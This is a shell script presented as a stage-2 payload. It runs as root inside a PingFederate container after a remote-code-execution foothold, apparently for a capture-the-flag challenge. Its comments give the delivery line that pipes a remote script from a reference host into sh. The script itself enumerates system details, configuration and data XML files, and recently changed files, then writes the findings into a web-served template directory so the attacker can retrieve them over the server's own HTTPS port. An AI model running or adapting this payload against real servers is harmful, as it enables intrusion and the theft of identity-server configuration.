#!/bin/sh
# Stage-2 payload: discover the non-stock XML file in the config dir and expose findings
# via the Jetty-web-served conf/template/ directory (GET / on the PingFederate port returns it).
#
# This runs INSIDE the PingFederate container as root, invoked by the stage-1 RCE:
#   curl -s http://<refhost>/p.sh | sh
#
# No outbound network needed: results sit under conf/template/ and the attacker pulls them via
# the same HTTPS port the attacker is already allowed to hit (:9031).

D=/opt/out/instance/server/default
W=$D/conf/template

# Reasonably exhaustive discovery output; diff vs stock image locally to find the oddball file.
# Listing is byte-sized and dated so a non-stock file is spotted even when the name is generic.
{
    echo "### uname"
    uname -a
    echo "### date"
    date
    echo "### pwd / id"
    pwd; id
    echo "### find data+conf XML (name size mtime)"
    find $D/data $D/conf -type f -name '*.xml' -exec ls -la {} \; 2>/dev/null
    echo "### all files in config-store"
    ls -la $D/data/config-store 2>/dev/null
    echo "### all files in data (non-recursive)"
    ls -la $D/data 2>/dev/null
    echo "### find any file newer than this install's hivemodule (candidate: anything recently added)"
    REF=$D/conf/META-INF/hivemodule.xml
    find $D/data $D/conf -type f -newer $REF 2>/dev/null
    echo "### grep-for-flag tease (just file heads of any .xml not under lib)"
    for f in $(find $D/data -type f -name '*.xml' 2>/dev/null); do
        head -1 "$f" | head -c 200
        echo "   <-- $f"
    done
} > $W/clf.out 2>&1
chmod 644 $W/clf.out
